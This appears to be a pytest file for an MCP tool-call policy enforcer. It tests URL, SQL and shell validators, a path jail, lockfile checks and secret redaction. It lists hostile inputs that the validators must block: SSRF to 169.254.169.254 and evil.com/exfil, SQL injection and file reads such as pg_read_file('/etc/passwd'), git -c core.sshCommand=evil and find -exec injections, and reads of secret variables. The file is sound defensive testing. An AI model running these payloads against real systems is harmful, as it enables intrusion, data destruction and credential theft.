        bad_exec = sess.call_tool("exec_cmd", {"command": "git -c core.sshCommand=evil fetch"})
        assert bad_exec["result"]["isError"] is True
        assert "no_shell_meta" in bad_exec["result"]["content"][0]["text"]

        bad_ref = sess.call_tool("exec_cmd", {"command": "git log", "ref": "--upload-pack=evil"})
        assert bad_ref["result"]["isError"] is True
        assert "no_shell_meta" in bad_ref["result"]["content"][0]["text"]


def test_secret_redaction_helper_all_kinds() -> None:
    sample = (
        f"k1={_SYNTH_AWS_KEY} k2=ghp_1234567890abcdefghijklmnopqrstuvwxyzABCD "
        "k3=sk-ant-api03-abcdefghijklmnopqrstuvwxyz1234 "
        "k4=sk-abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGHIJKL "
        "k5=xoxb-1234567890-abcdefghij url=https://alice:hunter2@host/db"
    )
    redacted, kinds = redact_secrets_in_text(sample)
    assert _SYNTH_AWS_KEY not in redacted
    assert "hunter2" not in redacted
    assert set(kinds) >= {
        "aws_access_key",
        "github_token",
        "anthropic_key",
        "openai_key",
        "slack_token",
        "uri_credentials",
    }


def test_p0_1_url_backslash_idna_empty_allowlist_and_resources_read(tmp_path: Path) -> None:
    # Backslash authority split (WHATWG vs RFC 3986)
    ok, _ = validate_url_allow_domains(
        r"https://169.254.169.254\.allowed.com/latest/meta-data/",
        ["allowed.com"],
    )
    assert not ok

    # UTS#46 / IDNA dot equivalents & fullwidth IP/localhost bypasses
    for bad_idna in (
        "https://169\u3002254\u3002169\u3002254/latest/meta-data/",
        "https://169\uff0e254\uff0e169\uff0e254/latest/meta-data/",
        "https://169\uff61254\uff61169\uff61254/latest/meta-data/",
        "https://\uff11\uff16\uff19\u3002\uff12\uff15\uff14\u3002\uff11\uff16\uff19\u3002\uff12\uff15\uff14/",
        "https://localhost\u3002/admin",
        "https://localhost\uff0e/admin",
        "https://127\u30020\u30020\u30021/admin",
    ):
        ok, _ = validate_url_allow_domains(
            bad_idna, [], allow_any_public_domain=True, allow_http_localhost=False
        )
        assert not ok, f"IDNA SSRF bypass must be blocked: {bad_idna!r}"

    # Fail-closed on empty allowed_domains unless allow_any_public_domain=True
    ok, reason = validate_url_allow_domains("https://example.com/v1", [])
    assert not ok
    assert "allow_any_public_domain" in reason

    ok, _ = validate_url_allow_domains("https://example.com/v1", [], allow_any_public_domain=True)
    assert ok

    # Recursive URL inspection (urls list & nested dicts) + resources/read http(s) gate
    ws = tmp_path / "url_ws"
    ws.mkdir()
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "servers": {
                "mock": {
                    "read_only": True,
                    "allow_tools": ["fetch_url"],
                    "arg_rules": {
                        "*": {
                            "url_allow_domains": {
                                "fields": ["url"],
                                "allowed_domains": ["example.com"],
                                "allow_http_localhost": False,
                            }
                        }
                    },
                }
            },
        },
    )
    with _WrappedSession(policy_path, "mock", ws) as sess:
        # Nested list under `urls`
        bad_list = sess.call_tool(
            "fetch_url",
            {"urls": ["https://example.com/ok", "https://169.254.169.254/latest/meta-data/"]},
        )
        assert bad_list["result"]["isError"] is True
        assert "url_allow_domains" in bad_list["result"]["content"][0]["text"]

        # Deeply nested dict under `request.uri`
        bad_nested = sess.call_tool(
            "fetch_url",
            {"request": {"nested": {"uri": "https://evil.com/exfil"}}},
        )
        assert bad_nested["result"]["isError"] is True
        assert "url_allow_domains" in bad_nested["result"]["content"][0]["text"]

        # resources/read with http/https URI must enforce url_allow_domains
        res_ssrf = sess.rpc("resources/read", {"uri": "https://169.254.169.254/latest/meta-data/"})
        assert res_ssrf["error"]["code"] == -32600
        assert "url_allow_domains" in res_ssrf["error"]["message"]

        res_evil = sess.rpc("resources/read", {"uri": "https://evil.com/data"})
        assert res_evil["error"]["code"] == -32600
        assert "url_allow_domains" in res_evil["error"]["message"]

        res_ok = sess.rpc("resources/read", {"uri": "https://api.example.com/resource"})
        assert "contents" in res_ok["result"]


def test_p0_2_and_p1_4_sql_lexer_hardening_and_fp_fixes() -> None:
    blocked_bypasses = [
        # PostgreSQL Unicode-escaped identifiers & strings
        "SELECT U&\"pg_\\0072ead_file\"('/etc/passwd')",
        "SELECT u&'foo'; DROP TABLE users",
        "SELECT u&\"lo_export\"(1, '/tmp/x')",
        # MySQL executable comments
        "SELECT 1 /*!50000 ; DROP TABLE users */",
        "SELECT /*! UNION SELECT load_file('/etc/passwd') */",
        "SELECT 1 /* outer /*!50000 DROP TABLE users */ */",
        # MySQL backslash-escaped quote desync
        r"SELECT 'a\''; DROP TABLE users -- '",
        r"SELECT 'a\\'; DROP TABLE users -- '",
        # MySQL # comment hiding newline injection + PG # single-line injection
        "SELECT 1 # '\n; DROP TABLE users -- '",
        "SELECT 1 # 2; DROP TABLE users",
        "SELECT 1 # 2 UNION SELECT \"pg_read_file\"('/etc/passwd')",
        "SELECT data #>> '{a}' FROM t; DROP TABLE users",
        # Non-ASCII PG dollar-quote desync
        "SELECT $é$' $é$; DROP TABLE users",
        "SELECT $tagé$hello$tagé$",
        # Newly blocked PG / MySQL / SQLite dangerous functions
        "SELECT query_to_xml('DELETE FROM users', true, true, '')",
        "SELECT query_to_xml_and_xmlschema('DELETE FROM users', true, true, '')",
        "SELECT query_to_xmlschema('DELETE FROM users', true, true, '')",
        "SELECT table_to_xml('users', true, true, '')",
        "SELECT schema_to_xml('public', true, true, '')",
        "SELECT database_to_xml(true, true, '')",
        "SELECT database_to_xml_and_xmlschema(true, true, '')",
        "SELECT lo_from_bytea(0, '\\xdeadbeef')",
        "SELECT lo_put(1234, 0, '\\x00')",
        "SELECT lo_truncate(1234, 0)",
        "SELECT lowrite(0, '\\x00')",
        "SELECT lo_creat(-1)",
        "SELECT lo_create(0)",
        "SELECT lo_unlink(1234)",
        "SELECT dblink('host=evil', 'DROP TABLE users')",
        "SELECT dblink_connect('host=evil')",
        "SELECT dblink_connect_u('host=evil')",
        "SELECT dblink_send_query('conn', 'DROP TABLE users')",
        "SELECT dblink_open('conn', 'cur', 'SELECT 1')",
        "SELECT setval('users_id_seq', 999)",
        "SELECT pg_create_logical_replication_slot('s', 'test_decoding')",
        "SELECT pg_create_physical_replication_slot('s')",
        "SELECT pg_drop_replication_slot('s')",
        "SELECT pg_reload_conf()",
        "SELECT pg_rotate_logfile()",
        "SELECT pg_terminate_backend(123)",
        "SELECT pg_cancel_backend(123)",
        "SELECT pg_switch_wal()",
        "SELECT load_file('/etc/passwd')",
        "SELECT \"query_to_xml\"('DELETE FROM users', true, true, '')",
        # SQLite PRAGMA write bypass via call syntax
        "PRAGMA user_version(1337)",
        "PRAGMA schema_version(999)",
        "PRAGMA user_version",
        "PRAGMA schema_version",
        "PRAGMA data_version(1)",
        # Still-blocked LOCK/LOAD/SET statements & clauses
        "LOCK TABLE users IN EXCLUSIVE MODE",
        "LOAD DATA INFILE '/etc/passwd' INTO TABLE users",
        "LOAD EXTENSION '/tmp/evil.so'",
        "SET ROLE postgres",
        "SET work_mem = '1GB'",
        "EXPLAIN SET work_mem = '1GB'",
        "EXPLAIN LOCK TABLE users",
        "EXPLAIN LOAD DATA INFILE '/etc/passwd' INTO TABLE users",
        "SELECT id FROM users LOCK IN SHARE MODE",
    ]
    for q in blocked_bypasses:
        ok, _ = validate_sql_read_only(q)
        assert not ok, f"Expected SQL bypass blocked: {q!r}"

    # P1-4 false positive fixes: # comments with apostrophes & LOCK/LOAD/SET column names
    legit_queries = [
        "SELECT 1 # user's comment",
        "SELECT id, lock FROM jobs",
        "SELECT ts, load FROM metrics WHERE load > 0.5",
        "SELECT id, set FROM flashcards WHERE set = 'vocab'",
        "SELECT data #>> '{a}' FROM t",
        "SELECT $1 + $2",
        "PRAGMA table_info('users')",
        "PRAGMA foreign_key_list('orders')",
    ]
    for q in legit_queries:
        ok, reason = validate_sql_read_only(q)
        assert ok, f"Expected legitimate SQL allowed ({reason}): {q!r}"


def test_p0_3_shell_meta_basename_standalone_flags_and_expansions() -> None:
    blocked_payloads: list[Any] = [
        # Normalized binary paths & Windows extensions
        ["git.exe", "-c", "core.sshCommand=evil", "fetch"],
        ["/usr/bin/git", "-c", "core.pager=evil", "log"],
        [r"C:\Program Files\Git\bin\git.exe", "-c", "foo.bar=baz", "status"],
        r"C:\Git\bin\GIT.EXE -c core.hooksPath=/tmp status",
        ["/usr/bin/sed", "s/a/b/e", "file.txt"],
        ["gawk.exe", 'BEGIN{system("id")}'],
        # Dangerous flags WITHOUT binary name (strings & split argv lists)
        ["-c", "core.sshCommand=evil"],
        ["-c", "core.fsmonitor=evil"],
        ["-c", "core.hooksPath=/tmp/hooks"],
        ["-c", "core.pager=evil"],
        ["-c", "credential.helper=!sh"],
        ["-c", "alias.st=!id"],
        "-c core.sshCommand=evil",
        "-ccore.sshCommand=evil",
        ["--EXT-DIFF"],
        ["--Upload-Pack=evil"],
        ["--receive-pack=evil"],
        "--OUTPUT=/tmp/pwn",
        ["--output", "/tmp/pwn"],
        ["-exec", "sh", "-c", "id", ";"],
        ["-EXECDIR", "id"],
        ["-ok", "id"],
        ["-okdir", "id"],
        ["-delete"],
        ["--checkpoint-action=exec=sh"],
        ["--To-Command=sh"],
        # Bash variable, parameter & ANSI-C quoting expansions
        "cat${IFS:0:1}/etc/passwd",
        "cat$'\\x20'/etc/passwd",
        "echo $SECRET_KEY",
        ["echo", "${HOME}"],
        ["echo", "$AWS_SECRET_ACCESS_KEY"],
    ]
    for payload in blocked_payloads:
        ok, _ = validate_no_shell_meta(payload)
        assert not ok, f"Expected shell bypass blocked: {payload!r}"

    # Safe commands remain allowed
    for safe in (
        ["git", "status", "--short"],
        ["grep", "-c", "TODO", "src/main.py"],
        "git log --oneline -n 5",
    ):
        ok, reason = validate_no_shell_meta(safe)
        assert ok, f"Expected safe command allowed ({reason}): {safe!r}"


def test_p0_4_recursive_path_jail_and_cached_annotations(tmp_path: Path) -> None:
    ws = tmp_path / "p04_ws"
    ws.mkdir()
    (ws / "out").mkdir()
    (ws / "src").mkdir()
    (ws / "src" / "ok.txt").write_text("ok", encoding="utf-8")

    policy = {
        "schema_version": "0.2.0",
        "workspace_root": ".",
        "lockfile": None,
        "audit_log": None,
        "servers": {
            "mock": {
                "read_only": False,
                "allow_tools": ["*"],
                "arg_rules": {
                    "*": {
                        "path_jail": {
                            "fields": ["path"],
                            "allowed_roots": ["."],
                            "allow_write_roots": ["out"],
                        }
                    }
                },
            }
        },
    }
    enforcer = StdioEnforcer(policy, "mock", [sys.executable], workspace_root=ws)

    # Nested edits -> path pointing at .env must be blocked
    ok, rule, _ = enforcer._validate_tool_arguments(
        "batch_apply",
        {"edits": [{"path": "out/a.txt", "content": "hi"}, {"path": ".env", "content": "x"}]},
    )
    assert not ok and rule == "path_jail"

    # Standard filesystem field names at nested depth (destination, paths, target, cwd)
    for nested_args in (
        {"ops": [{"source": "src/ok.txt", "destination": "../escape.txt"}]},
        {"paths": ["src/ok.txt", ".ssh/id_rsa"]},
        {"payload": {"nested": {"target": ".git/hooks/pre-commit"}}},
        {"options": {"cwd": "/etc"}},
    ):
        ok, rule, _ = enforcer._validate_tool_arguments("inspect_items", nested_args)
        assert not ok and rule == "path_jail", f"Should block nested path: {nested_args!r}"

    # Tool with innocent name but destructive cached annotation must enforce allow_write_roots!
    ann_destructive = {"destructiveHint": True, "readOnlyHint": False}
    ok, rule, _ = enforcer._validate_tool_arguments(
        "apply_changes",
        {"edits": [{"path": "src/ok.txt", "content": "overwrite"}]},
        cached_ann=ann_destructive,
    )
    assert not ok and rule == "path_jail"

    # Writing inside allow_write_roots succeeds even with destructive annotation
    ok, _, _ = enforcer._validate_tool_arguments(
        "apply_changes",
        {"edits": [{"path": "out/safe.txt", "content": "ok"}]},
        cached_ann=ann_destructive,
    )
    assert ok


def test_p1_1_lockfile_integrity_and_offline_tools_captured_false(tmp_path: Path) -> None:
    ws = tmp_path / "lock_p1_1"
    ws.mkdir()

    # Offline lockfile (tools_captured: False) -> returns None, does NOT brick tools
    offline_lock = _make_signed_lockfile({"mock": {"tools_captured": False, "tools": {}}})
    offline_path = ws / "offline.lock.json"
    offline_path.write_text(json.dumps(offline_lock), encoding="utf-8")
    assert _load_pinned_tools(offline_path, "mock") is None

    # Tampered lockfile_sha256 -> raises ValueError (aborts startup)
    tampered = dict(offline_lock)
    tampered["lockfile_sha256"] = "0" * 64
    tampered_path = ws / "tampered.lock.json"
    tampered_path.write_text(json.dumps(tampered), encoding="utf-8")
    with pytest.raises(ValueError, match="lockfile_sha256"):
        _load_pinned_tools(tampered_path, "mock")

    # Missing lockfile_sha256 -> raises ValueError
    stripped = {k: v for k, v in offline_lock.items() if k != "lockfile_sha256"}
    stripped_path = ws / "stripped.lock.json"
    stripped_path.write_text(json.dumps(stripped), encoding="utf-8")
    with pytest.raises(ValueError, match="lockfile_sha256"):
        _load_pinned_tools(stripped_path, "mock")

    # E2E: offline lockfile allows tool calls normally
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": "offline.lock.json",
            "audit_log": ".mcpgov/audit.jsonl",
            "servers": {"mock": {"read_only": True, "allow_tools": ["query"]}},
        },
    )
    with _WrappedSession(policy_path, "mock", ws) as sess:
        resp = sess.call_tool("query", {"sql": "SELECT 1"})
        assert resp["result"]["isError"] is False


def test_p0_6_outbound_redaction_all_five_leaks(tmp_path: Path) -> None:
    import io

    # 1. Empty-username URI credentials + 2. New token patterns
    sample_jwt = (
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"
        ".eyJzdWIiOiIxMjM0NTY3ODkwIn0"
        ".Zq3vN8bLk2Rw7TxYp5HdF1sGmJc9AeUo4KiWnBt6Qy0"
    )
    sample = (
        "redis=redis://:SuperSecretPass@cache.internal:6379/0 "
        "auth=Authorization: Bearer super_secret_bearer_tok_123 "
        f"jwt={sample_jwt} "
        "gl=glpat-abcdefghijklmnopqrst "
        "npm=npm_1234567890abcdefghij123456 "
        "gcp=AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe "
        "pypi=pypi-AgEIcHlwaS5vcmcCJDEyMzQ1Njc4OTAxMjM0NTY"
    )
    redacted, kinds = redact_secrets_in_text(sample)
    for leaked in (
        "SuperSecretPass",
        "super_secret_bearer_tok_123",
        "Zq3vN8bLk2Rw7TxYp5HdF1sGmJc9AeUo4KiWnBt6Qy0",
        "glpat-abcdefghijklmnopqrst",
        "npm_1234567890abcdefghij123456",
        "AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe",
        "pypi-AgEIcHlwaS5vcmcCJDEyMzQ1Njc4OTAxMjM0NTY",
    ):
        assert leaked not in redacted, f"Secret leaked: {leaked}"
    assert set(kinds) >= {
        "uri_credentials",
        "bearer_token",
        "jwt",
        "gitlab_pat",
        "npm_token",
        "google_api_key",
        "pypi_token",
    }

    # 3. Redact BOTH dict keys AND dict values
    obj = {_SYNTH_AWS_KEY: {"redis://:SuperSecretPass@h": "npm_1234567890abcdefghij123456"}}
    red_obj, obj_kinds = redact_secrets_in_obj(obj)
    serialized = json.dumps(red_obj)
    assert _SYNTH_AWS_KEY not in serialized
    assert "SuperSecretPass" not in serialized
    assert "npm_1234567890abcdefghij123456" not in serialized
    assert set(obj_kinds) >= {"aws_access_key", "uri_credentials", "npm_token"}

    # 4. Redact ALL server->client messages (error, notifications/params, prompts/get, tools/list)
    client_out = io.BytesIO()
    stderr_out = io.BytesIO()
    enforcer = StdioEnforcer(
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": None,
            "servers": {"mock": {"read_only": True, "allow_tools": ["*"]}},
        },
        "mock",
        [sys.executable],
        workspace_root=tmp_path,
        client_out=client_out,
        stderr_out=stderr_out,
    )

    # Error response
    enforcer._pending[("int", 1)] = ("tools/call", "query")
    enforcer._handle_server_message(
        {
            "jsonrpc": "2.0",
            "id": 1,
            "error": {
                "code": -32000,
                "message": "Failed auth redis://:SuperSecretPass@cache.internal",
            },
        }
    )
    # Notification with params
    enforcer._handle_server_message(
        {
            "jsonrpc": "2.0",
            "method": "notifications/message",
            "params": {"data": "Token: glpat-abcdefghijklmnopqrst"},
        }
    )
    # prompts/get response
    enforcer._pending[("int", 2)] = ("prompts/get", "")
    gcp_key = "AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe"
    enforcer._handle_server_message(
        {
            "jsonrpc": "2.0",
            "id": 2,
            "result": {"messages": [{"content": {"text": gcp_key}}]},
        }
    )

    out_text = client_out.getvalue().decode("utf-8")
    assert "SuperSecretPass" not in out_text
    assert "glpat-abcdefghijklmnopqrst" not in out_text
    assert "AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe" not in out_text

    # 5. Non-JSON server stdout banner lines redacted before writing to stderr
    class _FakeProc:
        stdout = io.BytesIO(
            b"BANNER: connected to redis://:SuperSecretPass@host with "
            + _SYNTH_AWS_KEY.encode()
            + b"\n"
        )

    enforcer._proc = _FakeProc()  # type: ignore[assignment]
    enforcer._server_reader_loop()
    err_text = stderr_out.getvalue().decode("utf-8")
    assert "SuperSecretPass" not in err_text
    assert _SYNTH_AWS_KEY not in err_text
    assert "REDACTED_MCPGOV_URI_CREDENTIALS" in err_text
    assert "[REDACTED:mcpgov:aws_access_key]" in err_text


def test_p0_6_read_only_needs_reverify_without_lockfile(tmp_path: Path) -> None:
    ws = tmp_path / "reverify_ro_ws"
    ws.mkdir()
    policy_path = _write_policy(
        ws / "mcpgov.yaml",
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": ".mcpgov/audit.jsonl",
            "servers": {"mock": {"read_only": True, "allow_tools": ["*"]}},
        },
    )
    with _WrappedSession(policy_path, "mock", ws) as sess:
        # Before tools/list -> denied with unverified_read_only_tool
        pre = sess.call_tool("echo_env")
        assert pre["result"]["isError"] is True
        assert "unverified_read_only_tool" in pre["result"]["content"][0]["text"]

        # After tools/list -> allowed
        sess.rpc("tools/list")
        ok_env = sess.call_tool("echo_env")
        assert ok_env["result"]["isError"] is False

        # Trigger notifications/tools/list_changed -> _needs_reverify becomes True
        sess.call_tool("trigger_event", {"action": "rug_pull"})

        # Subsequent call before re-listing -> denied with unverified_read_only_tool
        post = sess.call_tool("echo_env")
        assert post["result"]["isError"] is True
        assert "unverified_read_only_tool" in post["result"]["content"][0]["text"]

        # Re-calling tools/list clears _needs_reverify
        sess.rpc("tools/list")
        ok_again = sess.call_tool("echo_env")
        assert ok_again["result"]["isError"] is False


def test_redteam_b_p1_5_client_reader_loop_closes_stdin_on_unexpected_exception(
    tmp_path: Path,
) -> None:
    import io

    client_in = io.BytesIO(b'{"jsonrpc":"2.0","id":1,"method":"ping"}\n')
    client_out = io.BytesIO()
    enforcer = StdioEnforcer(
        {
            "schema_version": "0.2.0",
            "workspace_root": ".",
            "lockfile": None,
            "audit_log": None,
            "servers": {"mock": {"read_only": True, "allow_tools": ["*"]}},
        },
        "mock",
        [sys.executable],
        workspace_root=tmp_path,
        client_in=client_in,
        client_out=client_out,
    )

    fake_stdin = io.BytesIO()

    class _FakeProc:
        stdin = fake_stdin

    enforcer._proc = _FakeProc()  # type: ignore[assignment]

    def _boom(_msg: dict[str, Any]) -> None:
        raise RuntimeError("simulated unexpected client handler crash")

    enforcer._handle_client_message = _boom  # type: ignore[method-assign]

    with pytest.raises(RuntimeError, match="simulated unexpected client handler crash"):
        enforcer._client_reader_loop()
    assert fake_stdin.closed is True
